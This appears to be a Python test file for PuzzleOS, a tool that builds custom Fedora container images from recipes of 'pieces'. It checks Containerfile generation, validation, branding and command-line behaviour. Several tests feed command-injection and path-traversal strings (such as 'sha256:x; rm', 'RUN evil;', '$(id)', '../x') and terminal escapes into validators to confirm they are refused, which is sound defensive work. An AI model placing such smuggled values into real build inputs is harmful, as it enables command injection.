                     ("cinnamon", "recipe 1\ndesktop cinnamon\nshell bash\n"), ("xfce", "recipe 1\ndesktop xfce\nshell bash\npiece look\n"),
                     ("none", "recipe 1\ndesktop none\nshell fish\npiece dev\n"),
                     ("windows", "recipe 1\ndesktop tiny\nshell bash\npiece windows\n")):
    rc = R.parse(rtext)
    pl = resolve.resolve(rc, pcs)
    txt = gen.containerfile(pl, lock_for(pl), R.digest(rc))
    check("generator golden: " + gname, golden(gname + ".Containerfile", txt))
    check("generator: deterministic " + gname, txt == gen.containerfile(resolve.resolve(R.parse(rtext), pcs), lock_for(pl), R.digest(rc)))
    for line in txt.split("\n"):
        if line.startswith(("RUN", "COPY")):
            body = line.split("[", 1)
            if len(body) != 2 or not body[1].endswith("]"):
                check("generator: exec form only (%s)" % gname, False, line)
                break
            try:
                json.loads("[" + body[1])
            except ValueError:
                check("generator: exec form only (%s)" % gname, False, line)
                break
    else:
        check("generator: every RUN and COPY is a JSON list (%s)" % gname, True)
    check("generator: only known instructions (%s)" % gname,
          all(l == "" or l.startswith(("#", "FROM ", "LABEL ", "RUN ", "COPY ")) for l in txt.split("\n")))
    check("generator: base is pinned by digest (%s)" % gname, all("@sha256:" in l for l in txt.split("\n") if l.startswith("FROM ")))
check("generator: plasma has no COPY --from", "--from" not in gen.containerfile(resolve.resolve(R.parse(PLASMA), pcs), lock_for(resolve.resolve(R.parse(PLASMA), pcs)), "0" * 64))
check("generator: a bad digest is refused", raises(lambda: gen.containerfile(plan, {"base": {"ref": C.UBLUE_BASE, "digest": "sha256:x; rm"}, "tools": lock_for(plan)["tools"]}, "0" * 64)))
check("generator: repo_of strips the tag", gen.repo_of("ghcr.io/ublue-os/base-main:latest") == "ghcr.io/ublue-os/base-main" and gen.repo_of("localhost:5000/x/y:1") == "localhost:5000/x/y")

pg = resolve.resolve(R.parse("recipe 1\ndesktop gnome\nshell bash\n"), pcs)
check("generator: gnome starts from silverblue-main, pulled by digest, with the tools", pg.base_ref == "ghcr.io/ublue-os/silverblue-main:latest" and pg.session == "gnome"
      and "FROM ghcr.io/ublue-os/silverblue-main@sha256:" in gen.containerfile(pg, lock_for(pg), "0" * 64) and "puzzleos-tools" in gen.containerfile(pg, lock_for(pg), "0" * 64))
check("generator: pull refs follow the desktop's base", B.pull_refs(pg, "localhost/tools:1") == {"base": "ghcr.io/ublue-os/silverblue-main:latest", "tools": "localhost/tools:1"}
      and B.pull_refs(resolve.resolve(R.parse(TINY), pcs), None)["base"] == C.UBLUE_BASE and B.pull_refs(resolve.resolve(R.parse(PLASMA), pcs), None) == {"base": C.OFFICIAL})
for bad in ('base = "ghcr.io/evil/x:latest"', 'base = "ghcr.io/ublue-os/silverblue-main:latest\\nRUN x"', 'session = "a b"', 'session = "../x"'):
    check("piece attack refused: " + bad[:30], raises(lambda b=bad: P.validate(tomllib.loads(GOOD.replace('kind = "extra"', 'kind = "desktop"') + "\n" + b), "t"), PzError))
check("piece attack refused: base on an extra", raises(lambda: P.validate(tomllib.loads(GOOD + '\nbase = "ghcr.io/ublue-os/silverblue-main:latest"\n'), "t"), PzError))
check("piece attack refused: session on an extra", raises(lambda: P.validate(tomllib.loads(GOOD + '\nsession = "gnome"\n'), "t"), PzError))
check("shipped pieces: lean fights with every desktop that has its own login", all(d in allp["lean"].conflicts for d in ("plasma", "gnome", "cinnamon", "xfce", "cosmic", "none")))
check("shipped pieces: sway and niri share the lean bar and colours", all(d in resolve.resolve(R.parse("recipe 1\ndesktop %s\nshell bash\n" % d), allp).names for d in ("sway", "niri") for d in [d]) and
      all("lean/waybar" in open(os.path.join(SF, "usr/share/puzzle/pieces", d, "files", f)).read() for d, f in (("sway", "etc/sway/config"), ("niri", "etc/niri/config.kdl")))
      and "#9a4fcf" in open(os.path.join(SF, "usr/share/puzzle/pieces/sway/files/etc/sway/config")).read())
for d in ("gnome", "cinnamon", "xfce", "cosmic", "sway", "niri", "none", "tiny", "plasma"):
    pl_ = resolve.resolve(R.parse("recipe 1\ndesktop %s\nshell bash\npiece bluetooth\npiece printing\npiece gaming\npiece office\npiece dev\n" % d), allp) if d != "none" else resolve.resolve(R.parse("recipe 1\ndesktop none\nshell bash\npiece bluetooth\npiece printing\npiece dev\n"), allp)
    check("shipped pieces: %s + bluetooth, printing, dev (and more) resolve" % d, bool(pl_.names) and "bluetooth.service" in pl_.services)
check("shipped pieces: none cannot take gaming or office", all(raises(lambda x=x: resolve.resolve(R.parse("recipe 1\ndesktop none\nshell bash\npiece %s\n" % x), allp), PzError, "cannot be in") for x in ("gaming", "office")))
check("shipped pieces: none cannot take windows", raises(lambda: resolve.resolve(R.parse("recipe 1\ndesktop none\nshell bash\npiece windows\n"), allp), PzError, "cannot be in"))
wp = resolve.resolve(R.parse("recipe 1\ndesktop tiny\nshell bash\npiece windows\n"), allp)
wc = gen.containerfile(wp, lock_for(wp), "0" * 64)
check("windows: Bottles comes by preinstall, with the service that installs it", wp.flatpaks == ["com.usebottles.bottles"] and "puzzleos-flatpak-preinstall.service" in wp.services)
check("windows: build.sh runs after the packages and the files", 0 < wc.index('"wine-core"') < wc.index("pieces/windows/files/") < wc.index("/pz-piece/build.sh"), wc)
check("windows: nothing that runs .exe files without asking", not {"wine", "wine-desktop", "wine-systemd"} & set(wp.packages))
check("shipped pieces: xfce and cinnamon take their own login, not lean's", "xlogin" in resolve.resolve(R.parse("recipe 1\ndesktop xfce\nshell bash\n"), allp).names and "lean" not in resolve.resolve(R.parse("recipe 1\ndesktop cinnamon\nshell bash\n"), allp).names)
check("shipped pieces: gnome and cosmic need no helper piece", resolve.resolve(R.parse("recipe 1\ndesktop cosmic\nshell bash\n"), allp).names == ["cosmic", "bash"])
check("shipped pieces: every file a greetd desktop ships is executable where it must be", all(os.access(os.path.join(SF, "usr/share/puzzle/pieces", d, "files/usr/bin/puzzle-" + d), os.X_OK) for d in ("tiny", "sway", "niri")))

# the session check runs the real script against a fake tree
def session_ok(sess, tree):
    root = os.path.join(tmp, "sess%d" % len(os.listdir(tmp)))
    for rel, body in tree.items():
        os.makedirs(os.path.dirname(os.path.join(root, rel)), exist_ok=True)
        open(os.path.join(root, rel), "w").write(body)
    script = B.SESSION_CHECK.replace("/usr/share", root + "/usr/share").replace("/etc/greetd", root + "/etc/greetd")
    return subprocess.run(["/bin/bash", "-c", script, "pz", sess], capture_output=True, text=True, env={"PATH": "/usr/bin:/bin"}).returncode == 0
check("session check: a .desktop whose program exists passes", session_ok("gn", {"usr/share/wayland-sessions/gn.desktop": "[Desktop Entry]\nExec=/bin/sh --x\n"}))
check("session check: a .desktop whose program is missing fails", not session_ok("gn", {"usr/share/xsessions/gn.desktop": "[Desktop Entry]\nExec=/nonexistent/gnome-session\n"}))
check("session check: no session fails", not session_ok("gn", {"usr/share/xsessions/other.desktop": "Exec=/bin/sh\n"}))
check("session check: a greetd environment whose command exists passes", session_ok("sh", {"etc/greetd/environments": "sh\n"}))
check("session check: a greetd environment whose command is missing fails", not session_ok("nosuchcmd", {"etc/greetd/environments": "nosuchcmd\n"}))
check("session check: a name that is only a prefix of an environment fails", not session_ok("s", {"etc/greetd/environments": "sh\n"}))
# a hostile but valid-looking piece cannot break out of the Containerfile
evil = synth(evil={"packages": ["a-b.c+d_e"], "services": ["x@y.service"]})
pe = resolve.resolve(R.parse(PLASMA + "piece evil\n"), evil)
te = gen.containerfile(pe, lock_for(pe), "0" * 64)
check("generator: every value only inside JSON strings", "a-b.c+d_e" in te and all(l.split(" ")[0] in ("", "#", "FROM", "LABEL", "RUN", "COPY") or l.startswith("#") for l in te.split("\n")))
sneaky = P.Piece({"name": "s", "summary": "x", "kind": "extra", "packages": ['a"], "b": ["x']}, "/n", "yours")        # bypasses validate(): the generator must still quote
ps = resolve.resolve(R.parse(PLASMA), pcs)
ps.packages = ['a"]\nRUN evil; "x']
tx = gen.containerfile(ps, lock_for(ps), "0" * 64)
check("generator: even an unvalidated value cannot start a new line", all(l == "" or l.startswith(("#", "FROM ", "LABEL ", "RUN ", "COPY ")) for l in tx.split("\n")), tx)

# the context directory
sy = Sys(TINY)
rec, pl = B.make_plan(sy.host)
ctx = os.path.join(tmp, "ctxtest")
gen.stage_context(sy.host, pl, ctx, "FROM x\n", None)
check("context: Containerfile, helpers and files are staged", all(os.path.exists(os.path.join(ctx, x)) for x in ("Containerfile", "pz-dnf.sh", "pz-image.sh", "pz-brand/brand-logos.py", "pz-brand/logo.svg", "pz-brand/pixel.txt", "pieces/lean/files/etc/greetd/config.toml", "pieces/zsh/build.sh", "pieces/tiny/files/etc/xdg/labwc/rc.xml")))

# ================================================================== logos
import glob  # noqa: E402
import importlib.util  # noqa: E402
import re  # noqa: E402
import struct  # noqa: E402
spec = importlib.util.spec_from_file_location("brand_logos", os.path.join(LIB, "brand", "brand-logos.py"))
BL = importlib.util.module_from_spec(spec)
spec.loader.exec_module(BL)


def read(p):
    with open(p, "rb") as f:
        return f.read()


def fake_png(w, h):
    return b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR" + struct.pack(">II", w, h) + b"old"


fr = os.path.join(tmp, "brandroot")
olds = {"usr/share/pixmaps/fedora-logo.png": fake_png(60, 20), "usr/share/pixmaps/fedora-logo.ico": b"old",
        "usr/share/pixmaps/fedora_whitelogo.svg": b"old", "usr/share/pixmaps/system-logo-white.png": fake_png(32, 32),
        "usr/share/icons/hicolor/48x48/apps/fedora-logo-icon.png": fake_png(48, 48),
        "usr/share/icons/hicolor/scalable/apps/start-here.svg": b"old", "usr/share/plymouth/themes/spinner/watermark.png": fake_png(149, 43),
        "usr/share/pixmaps/other.png": b"keep", "usr/lib/os-release": b'NAME="PuzzleOS"\nLOGO=fedora-logo-icon\nID=fedora\n'}
for rel, data in olds.items():
    os.makedirs(os.path.dirname(os.path.join(fr, rel)), exist_ok=True)
    with open(os.path.join(fr, rel), "wb") as f:
        f.write(data)
BL.main(fr)
now = {rel: read(os.path.join(fr, rel)) for rel in olds}
check("logos: every Fedora logo file is replaced, others stay", [r for r in olds if now[r] == olds[r]] == ["usr/share/pixmaps/other.png"], [r for r in olds if now[r] == olds[r]])
check("logos: PNGs keep their size", all(now[r][16:24] == olds[r][16:24] for r in olds if r.endswith(".png") and r not in ("usr/share/pixmaps/other.png", "usr/share/plymouth/" + BL.WATERMARK)))
check("logos: the boot picture gets our own size", now["usr/share/plymouth/" + BL.WATERMARK][16:24] == struct.pack(">II", *BL.BOOT))
check("logos: os-release names ours", b"\nLOGO=puzzleos-logo\n" in now["usr/lib/os-release"] and b"fedora-logo" not in now["usr/lib/os-release"])
check("logos: our logo for the light About page", all(read(os.path.join(LIB, "brand", "logo.svg")) == read(os.path.join(fr, BL.ICONS, n)) for n in ("puzzleos-logo-text.svg", "puzzleos-logo-text-dark.svg")))
with open(os.path.join(fr, "usr/lib/os-release"), "w") as f:
    f.write("  LOGO=fedora-logo-icon\n")
try:
    BL.name_logo(fr)
    stopped = False
except SystemExit:
    stopped = True
check("logos: the build fails while os-release names a Fedora logo", stopped)


ICON = os.path.join(ROOT, "system_files/usr/share/icons/hicolor")
check("logos: the same drawing in branding/, the menu and the app icon", len({read(p) for p in (
    os.path.join(LIB, "brand", "logo.svg"), os.path.join(ROOT, "branding/logo.svg"),
    os.path.join(ICON, "scalable/apps/puzzleos-logo.svg"), os.path.join(ICON, "scalable/apps/puzzleos.svg"))}) == 1)
MENU = read(os.path.join(ICON, "scalable/apps/puzzleos-menu.svg"))
check("logos: the menu icon is outlines in the text colour, white by default", b'class="ColorScheme-Text" fill="currentColor"' in MENU
      and b"color:#ffffff" in MENU and MENU.count(b"<path") == 1)
check("logos: its dark twin is the same drawing", read(os.path.join(SF, "usr/share/puzzle-welcome/menu-dark.svg")) == MENU.replace(b"#ffffff", b"#232629"))
GR = BL.load_pixels(read(os.path.join(LIB, "brand", "pixel.txt")).decode())


def pixels(png):
    w, h = struct.unpack(">II", png[16:24])
    n = struct.unpack(">I", png[33:37])[0]
    raw = BL.zlib.decompress(png[41:41 + n])
    return w, h, [[raw[y * (4 * w + 1) + 1 + 4 * x:y * (4 * w + 1) + 5 + 4 * x] for x in range(w)] for y in range(h)]


for w, h in ((8, 8), (16, 16), (22, 40), (60, 20), (149, 43), (144, 144), (1, 1)):
    pw, ph, px = pixels(BL.render(GR, w, h))
    seen = {c for row in px for c in row}
    check("logos: a %dx%d picture is drawn, inside its borders" % (w, h), (pw, ph) == (w, h) and len(px) == h and all(len(r) == w for r in px)
          and (min(w, h) < 16 or (bytes(4) in seen and b"\xff\xff\xff\xff" in seen)), seen)
_, _, px = pixels(BL.render(GR, 144, 144))
check("logos: big pixels are whole", all(px[y][x] == px[y // 3 * 3][x // 3 * 3] for y in range(144) for x in range(144)))
for bad in ("16\n....\n", "2\n..\n...\n"):
    try:
        BL.load_pixels(bad)
        check("logos: a broken drawing is refused", False, bad)
    except ValueError:
        check("logos: a broken drawing is refused", True)
im = os.path.join(tmp, "initramfs.img")
with open(im, "wb") as f:
    f.write(b"ORIGINAL" * 7 + b"x")
wm = os.path.join(tmp, "wm.png")
with open(wm, "wb") as f:
    f.write(b"PNGDATA")
real_run = BL.subprocess.run
SPLASH = b"drwxr-xr-x   2 root     root            0 Jan  1  1970 usr/share/plymouth/themes/spinner\n"
BL.subprocess.run = lambda *a, **k: type("R", (), {"stdout": SPLASH})()
BL.initramfs(wm, im)
with open(im, "rb") as f:
    grown = f.read()
check("logos: the initramfs keeps its bytes, the picture is appended on a 512 byte border",
      grown.startswith(b"ORIGINAL" * 7 + b"x") and grown[512:518] == b"070701" and b"PNGDATA" in grown and b"TRAILER!!!" in grown and len(grown) % 512 == 0)
BL.initramfs(wm, im)
check("logos: a second run does not append the same picture again", os.path.getsize(im) == len(grown))
BL.subprocess.run = lambda *a, **k: type("R", (), {"stdout": SPLASH.replace(b"spinner\n", b"spinner/x.png\n")})()
with open(wm, "wb") as f:
    f.write(b"OTHERPNG")
BL.initramfs(wm, im)
BL.subprocess.run = real_run
with open(im, "rb") as f:
    check("logos: an initramfs without the splash is left alone", f.read() == grown)
for name, theme in (("base", True), ("nosplash", False)):
    br = os.path.join(tmp, "brand-" + name)
    os.makedirs(os.path.join(br, "usr/share/plymouth/themes/spinner" if theme else "usr/share"))
    if theme:
        open(os.path.join(br, "usr/share/plymouth/themes/spinner/spinner.plymouth"), "w").close()
    added = BL.replace(br, GR, "<svg/>")
    wp = os.path.join(br, "usr/share/plymouth", BL.WATERMARK)
    if theme:
        check("logos: a spinner theme without a watermark gets one, and it counts for the initramfs",
              os.path.exists(wp) and read(wp)[16:24] == struct.pack(">II", *BL.BOOT) and "usr/share/plymouth/" + BL.WATERMARK in added, added)
    else:
        check("logos: a system without the spinner theme gets no watermark", not os.path.exists(wp) and added == [], added)
check("logos: the base image build runs the same script", "/usr/lib/puzzle/pz/brand/brand-logos.py" in read(os.path.join(ROOT, "build_files", "build.sh")).decode())
for d in ("tiny", "plasma"):
    bp = resolve.resolve(R.parse("recipe 1\ndesktop %s\nshell bash\n" % d), pcs)
    check("logos: a %s puzzle runs the script" % d, "/pz-brand/brand-logos.py" in gen.containerfile(bp, lock_for(bp), "0" * 64))

# ================================================================== commands (fake runner)
s = Sys(TINY)
rc, out = s.run("pzls")
check("pzls: lists pieces and marks the recipe", rc == 0 and "tiny" in out and "yes" in out and "needed" in out, out)
rc, out = s.run("pzls", "--json")
d = json.loads(out)
check("pzls --json is valid JSON with every piece", rc == 0 and {p["name"] for p in d["pieces"]} >= {"tiny", "plasma", "gaming"} and next(p for p in d["pieces"] if p["name"] == "gaming")["in_recipe"])
check("pzls --json marks needed pieces", next(p for p in d["pieces"] if p["name"] == "lean")["needed"])
rc, out = s.run("pzcat", "tiny")
check("pzcat shows packages and files", rc == 0 and "labwc" in out and "/etc/xdg/labwc/rc.xml" in out, out)
rc, out = s.run("pzcat", "zsh")
check("pzcat shows build.sh", "build.sh" in out and "useradd" in out)
rc, out = s.run("pzcat", "nope")
check("pzcat: unknown piece exits 1", rc == 1)
rc, out = s.run("pzcat", "../x")
check("pzcat: a path is not a piece name", rc == 2)
rc, out = s.run("pzcat", "tiny", "--json")
check("pzcat --json", rc == 0 and json.loads(out)["name"] == "tiny" and json.loads(out)["files"])
rc, out = s.run("pzdump")
check("pzdump shows recipe and packages", rc == 0 and "desktop tiny" in out and "steam" in out and "greetd.service" in out)
rc, out = s.run("pzdump", "--json")
check("pzdump --json", rc == 0 and json.loads(out)["plan"]["base"] == "ublue")
rc, out = Sys().run("pzdump")
check("pzdump without a recipe says so", rc == 1)

# pzcat must not send terminal escapes from a piece's build.sh
ev = Sys(TINY)
os.makedirs(ev.root + "/etc/puzzle/pieces")
mkpiece(ev.root + "/etc/puzzle/pieces", "esc", GOOD.replace('"t"', '"esc"', 1), build="#!/bin/bash\necho \x1b[2J \x1b]0;pwned\x07\n")
rc, out = ev.run("pzcat", "esc")
check("pzcat: control characters of a build.sh are shown escaped", "\x1b" not in out and "\\x1b" in out)
rc, out = ev.run("pzls")
check("pzls: your own pieces are marked yours", "yours" in out and "esc" in out)

# pzinit
si = Sys()
rc, out = si.run("pzinit", "--desktop", "tiny", "--shell", "fish", "--piece", "put", "--piece", "gaming")
rec_text = open(si.root + "/etc/puzzle/recipe").read()
check("pzinit writes the recipe in canonical form", rc == 0 and rec_text == "recipe 1\ndesktop tiny\nshell fish\npiece gaming\npiece put\n", rec_text)
check("pzinit: the recipe is world readable and not writable", stat.S_IMODE(os.stat(si.root + "/etc/puzzle/recipe").st_mode) == 0o644)
check("pzinit refuses to replace a recipe", si.run("pzinit", "--desktop", "tiny")[0] == 1)
check("pzinit --force replaces", si.run("pzinit", "--force", "--desktop", "tiny", "--shell", "bash")[0] == 0 and "desktop tiny" in open(si.root + "/etc/puzzle/recipe").read())
check("pzinit refuses an impossible recipe and writes nothing", (lambda x: x[0] == 1 and not os.path.exists(x[1]))((Sys().run("pzinit", "--desktop", "plasma", "--piece", "lean"))[0:1] + (Sys().root + "/etc/puzzle/recipe",)))
sq = Sys(answers="8\n3\n1 2\n", interactive=True)
rc, out = sq.run("pzinit")
n = next(l.split(".")[0].strip() for l in out.splitlines() if ". xfce" in l)
for ans, want in (("1", True), ("2", False), ("\n2", False)):
    sl = Sys(answers="%s\n%s\n1\n\n" % (n, ans), interactive=True)
    rl, ol = sl.run("pzinit")
    text = open(sl.root + "/etc/puzzle/recipe").read()
    check("pzinit: xfce asks for the look, no answer is taken for one (%r)" % ans, rl == 0 and "how should xfce look?" in ol and "desktop xfce" in text
          and ("piece look" in text) == want and ". look" not in ol, ol)
check("pzinit: no look question for tiny", "look?" not in out, out)
check("pzinit asks, recommended first", rc == 0 and out.index("1. plasma") < out.index("tiny") and "(recommended)" in out, out)
check("pzinit: answers become the recipe", "desktop tiny" in open(sq.root + "/etc/puzzle/recipe").read() and "shell zsh" in open(sq.root + "/etc/puzzle/recipe").read(), open(sq.root + "/etc/puzzle/recipe").read())
check("pzinit without a terminal and without options says why", Sys().run("pzinit")[0] == 2)
check("pzinit needs root", Sys(is_root=False).host.__class__ is H.Host and raises(lambda: H.Host(runner=FakeRunner(), root="/nonexistent", is_root=False, rootless=False).need_root("pzinit"), PzError, "needs root"))

# pzadd / pzrm
sa = Sys(PLASMA)
rc, out = sa.run("pzadd", "gaming")
check("pzadd adds a piece", rc == 0 and "piece gaming" in open(sa.root + "/etc/puzzle/recipe").read())
check("pzadd tells what a piece needs", "needs: lean" in Sys(PLASMA).run("pzadd", "tiny")[1])
rc, out = sa.run("pzadd", "gaming")
check("pzadd twice is an error", rc == 1)
rc, out = sa.run("pzadd", "lean")
check("pzadd refuses a conflict and writes nothing", rc == 1 and "lean" not in open(sa.root + "/etc/puzzle/recipe").read() and "cannot be in the same system" in out + "", out)
rc, out = sa.run("pzadd", "tiny")
check("pzadd of a desktop replaces the desktop", rc == 0 and "desktop tiny" in open(sa.root + "/etc/puzzle/recipe").read() and "desktop plasma" not in open(sa.root + "/etc/puzzle/recipe").read())
rc, out = sa.run("pzrm", "gaming")
check("pzrm removes a piece", rc == 0 and "gaming" not in open(sa.root + "/etc/puzzle/recipe").read())
check("pzrm of a piece that is not there", sa.run("pzrm", "gaming")[0] == 1)
check("pzrm refuses to remove the desktop", sa.run("pzrm", "tiny")[0] == 1 and "a system needs one" in sa.run("pzrm", "tiny")[1] and "desktop tiny" in open(sa.root + "/etc/puzzle/recipe").read())
check("pzadd without a recipe points to pzinit", "pzinit" in Sys().run("pzadd", "gaming")[1])
sb = Sys("recipe 1\ndesktop tiny\nshell bash\nrun x\n")
check("pzadd refuses a broken recipe and does not rewrite it", sb.run("pzadd", "gaming")[0] == 1 and open(sb.root + "/etc/puzzle/recipe").read().endswith("run x\n"))
check("pzadd: a comment block above the recipe is kept", (lambda x: (x.run("pzadd", "put"), open(x.root + "/etc/puzzle/recipe").read().startswith("# mine\n"))[1])(Sys("# mine\n" + PLASMA)))

# pzmk
def mk(sy, *args, answers=None):
    return sy.run("pzmk", *args)


sm = Sys(TINY)
rc, out = mk(sm, "--yes", "--tools-image", "localhost/tools:1")
sub = sm.runner.sub
check("pzmk --yes builds and passes", rc == 0 and "passed its checks" in out, out)
check("pzmk: bases are pulled (policy decides), digests read", len(sub("pull", "--quiet")) == 2 and len(sub("image", "inspect", "--format", "{{.Digest}}")) == 2)
check("pzmk commits only once, at the end", "--layers=false" in sub("build")[0])
check("pzmk: build never pulls by itself and uses a pinned context", sub("build")[0][2] == "--pull=never" and "localhost/puzzleos-custom:next" in sub("build")[0])
check("pzmk: the Containerfile and lock are written", os.path.exists(sm.root + C.BUILD_DIR + "/Containerfile") and os.path.exists(sm.root + C.LOCK_FILE))
lock = json.load(open(sm.root + C.LOCK_FILE))
check("pzmk: the lock holds the base digests", lock["base"]["digest"] == DIG[C.UBLUE_BASE] and lock["tools"]["ref"] == "localhost/tools:1" and lock["tools"]["digest"] == DIG["localhost/tools:1"], lock)
check("pzmk: the lock holds the recipe digest and piece hashes", lock["recipe_sha256"] == R.digest(R.parse(TINY)) and "tiny" in lock["pieces"])
check("pzmk: checks run in the built image", len(sub("run")) >= 8 and all("--network=none" in c for c in sub("run")))
check("pzmk: :next becomes :current and the old name is dropped", "localhost/puzzleos-custom:current" in sm.runner.images and "localhost/puzzleos-custom:next" not in sm.runner.images)
check("pzmk: the built image is checked and named by its ID", all("b" * 64 in c for c in sub("run")) and ["b" * 64, "localhost/puzzleos-custom:current"] in [c[2:] for c in sub("tag")])
check("pzmk: dangling layers are pruned", len(sub("image", "prune", "--force")) == 1)
check("pzmk: the state says built and checked", sm.state().get("checked") is True and sm.state()["built"]["image"].endswith(":current"))
check("pzmk: nothing touched the running system (no bootc, no systemctl)", not sm.runner.where(C.BOOTC) and not [c for c in sm.runner.calls if c[0] == C.SYSTEMCTL])
check("pzmk: the build log is kept", "fake build output" in open(sm.root + C.LOG_FILE).read())

# plan, change report, prompt
sp = Sys(TINY)
rc, out = mk(sp, "--plan", "--tools-image", "localhost/tools:1")
check("pzmk --plan shows plan and does nothing", rc == 0 and "plan:" in out and "first build" in out and not sp.runner.sub("pull") and not sp.runner.sub("build"), out)
check("pzmk --plan needs no root", Sys(TINY, is_root=False).run("pzmk", "--plan")[0] == 0)
rc, out = mk(sp, "--plan", "--json")
check("pzmk --plan --json", rc == 0 and json.loads(out)["plan"]["desktop"] == "tiny" and "space" in json.loads(out))
rc, out = mk(sp, "--json")
check("pzmk --json without --yes refuses to ask", rc == 2 and "cannot ask" in out)
check("pzmk without a terminal and without --yes refuses", mk(Sys(TINY), "--tools-image", "localhost/tools:1")[0] == 2)
sn = Sys(TINY, interactive=True, answers="n\n")
rc, out = mk(sn, "--tools-image", "localhost/tools:1")
check("pzmk: answering no builds nothing", rc == 1 and not sn.runner.sub("build") and not sn.runner.sub("pull"), out)
sy = Sys(TINY, interactive=True, answers="y\n")
rc, out = mk(sy, "--tools-image", "localhost/tools:1")
check("pzmk: answering y builds", rc == 0 and sy.runner.sub("build"))
check("pzmk: asks before building and shows the plan first", out.index("plan:") < out.index("Build this now?"))
check("pzmk: only an explicit yes counts", all(not (lambda x: (mk(x, "--tools-image", "localhost/tools:1"), bool(x.runner.sub("build")))[1])(Sys(TINY, interactive=True, answers=a)) for a in ("\n", "ye\n", "yes please\n", "Y E S\n", "no\n")))
rc, out = mk(Sys(TINY, is_root=False, pieces=True).__class__(TINY).__class__ and Sys(TINY), "--yes", "--tools-image", "localhost/tools:1")
check("pzmk needs root for a build", raises(lambda: H.Host(runner=FakeRunner(), root="/", is_root=False, rootless=False).need_root("pzmk"), PzError))
s2 = Sys(TINY)
mk(s2, "--yes", "--tools-image", "localhost/tools:1")
open(s2.root + "/etc/puzzle/recipe", "w").write(TINY + "piece dev\npiece put\n")
rc, out = mk(s2, "--plan", "--tools-image", "localhost/tools:1")
check("pzmk shows what changed since the last build", "pieces added: dev, put" in out and "packages added:" in out and "cmake" in out, out)
open(s2.root + "/etc/puzzle/recipe", "w").write(TINY.replace("zsh", "fish"))
rc, out = mk(s2, "--plan", "--tools-image", "localhost/tools:1")
check("pzmk change report: shell swapped", "pieces added: fish" in out and "pieces removed: zsh" in out, out)
check("pzmk says which pieces run code", "build.sh of these pieces will run as root" in mk(Sys(TINY), "--plan")[1])
s3 = Sys(TINY)
os.makedirs(s3.root + "/etc/puzzle/pieces")
mkpiece(s3.root + "/etc/puzzle/pieces", "mine", GOOD.replace('"t"', '"mine"', 1))
open(s3.root + "/etc/puzzle/recipe", "w").write(TINY + "piece mine\n")
check("pzmk warns about your own pieces", "YOUR OWN pieces" in mk(s3, "--plan")[1])

# not enough space: found BEFORE anything is pulled or built
sl = Sys(TINY, free=2 * GiB)
rc, out = mk(sl, "--yes", "--tools-image", "localhost/tools:1")
check("pzmk: not enough space is refused", rc == 1 and "not enough disk space" in out + "", out)
check("pzmk: not enough space is found before pull and build", not sl.runner.sub("pull") and not sl.runner.sub("build"))
check("pzmk: not enough space changes nothing", not sl.state() and not os.path.exists(sl.root + C.BUILD_DIR))
lo = Sys(TINY, free=int(18 * GiB))
check("pzmk: free space just below the estimate is refused, just above is accepted",
      mk(lo, "--yes", "--tools-image", "localhost/tools:1")[0] == 1 and mk(Sys(TINY, free=int(40 * GiB)), "--yes", "--tools-image", "localhost/tools:1")[0] == 0)
sx = Sys(TINY, free=int(14 * GiB))
sx.runner.images |= {C.UBLUE_BASE, "localhost/tools:1"}
check("pzmk: images that are already there are not counted again", mk(sx, "--yes", "--tools-image", "localhost/tools:1")[0] == 0)

# failures keep the last good image
sf = Sys(TINY)
mk(sf, "--yes", "--tools-image", "localhost/tools:1")
good_state = json.dumps(sf.state(), sort_keys=True)
open(sf.root + "/etc/puzzle/recipe", "w").write(TINY + "piece dev\n")
sf.runner.build_rc = 1
sf.runner.calls.clear()
rc, out = mk(sf, "--yes", "--tools-image", "localhost/tools:1")
check("failed build: exit 4 and says the last image is unchanged", rc == 4 and "last good image is unchanged" in out + "", out)
check("failed build keeps the last image", "localhost/puzzleos-custom:current" in sf.runner.images and "localhost/puzzleos-custom:next" not in sf.runner.images)
check("failed build: :current was not retagged or removed", not sf.runner.sub("tag") and not [c for c in sf.runner.sub("rmi") if c[-1].endswith(":current")])
check("failed build: the state is unchanged", json.dumps(sf.state(), sort_keys=True) == good_state)
sf.runner.build_rc = 0
sf.runner.check_fail = "NetworkManager"
sf.runner.calls.clear()
rc, out = mk(sf, "--yes", "--tools-image", "localhost/tools:1")
check("failed check: the image is thrown away, the last one stays", rc == 4 and "did not pass its checks" in out + "" and "localhost/puzzleos-custom:next" not in sf.runner.images and "localhost/puzzleos-custom:current" in sf.runner.images and not sf.runner.sub("tag"))
check("failed check: the state is unchanged", json.dumps(sf.state(), sort_keys=True) == good_state)
sf.runner.check_fail = None
sf.runner.pull_rc = 1
sf.runner.calls.clear()
rc, out = mk(sf, "--yes", "--tools-image", "localhost/tools:1")
check("failed pull (unsigned): nothing is built", rc == 4 and not sf.runner.sub("build") and "never builds from an unsigned" in out + "", out)
check("pzmk --json on failure prints JSON", json.loads(mk(sf, "--yes", "--json", "--tools-image", "localhost/tools:1")[1])["ok"] is False)
sj = Sys(TINY)
rc, out = mk(sj, "--yes", "--json", "--tools-image", "localhost/tools:1")
dj = json.loads(out)
check("pzmk --yes --json: clean JSON, no chatter", rc == 0 and dj["ok"] is True and dj["image"].endswith(":current") and all(c["ok"] for c in dj["checks"]), out[:300])

# own packages and Flatpak apps
sp = Sys(PLASMA)
rc, out = sp.run("pzadd", "--package", "htop")
check("pzadd --package writes the line", rc == 0 and "package htop" in open(sp.root + "/etc/puzzle/recipe").read(), out)
check("pzadd --flatpak writes the line", sp.run("pzadd", "--flatpak", "org.gimp.GIMP")[0] == 0 and "flatpak org.gimp.GIMP" in open(sp.root + "/etc/puzzle/recipe").read())
check("pzadd --package twice is an error", sp.run("pzadd", "--package", "htop")[0] == 1)
for bad in ("--installroot=/x", "/usr/bin/id", "lib*", "a b", "$(id)", "https://x.example/a.rpm"):
    r_, o_ = sp.run("pzadd", "--package", bad)
    check("pzadd --package refuses %r" % bad, r_ in (1, 2) and bad.replace("\n", "") not in open(sp.root + "/etc/puzzle/recipe").read())
check("pzadd --flatpak refuses a name that is no id", sp.run("pzadd", "--flatpak", "gimp")[0] == 2)
check("pzadd: a name and --package together are refused", sp.run("pzadd", "gaming", "--package", "btop")[0] == 2)
rc, out = sp.run("pzdump", "--json")
dd = json.loads(out)
check("pzdump --json shows own packages and apps", dd["recipe"]["packages"] == ["htop"] and dd["recipe"]["flatpaks"] == ["org.gimp.GIMP"]
      and "htop" in dd["plan"]["packages"] and "org.gimp.GIMP" in dd["plan"]["flatpaks"], out[:300])
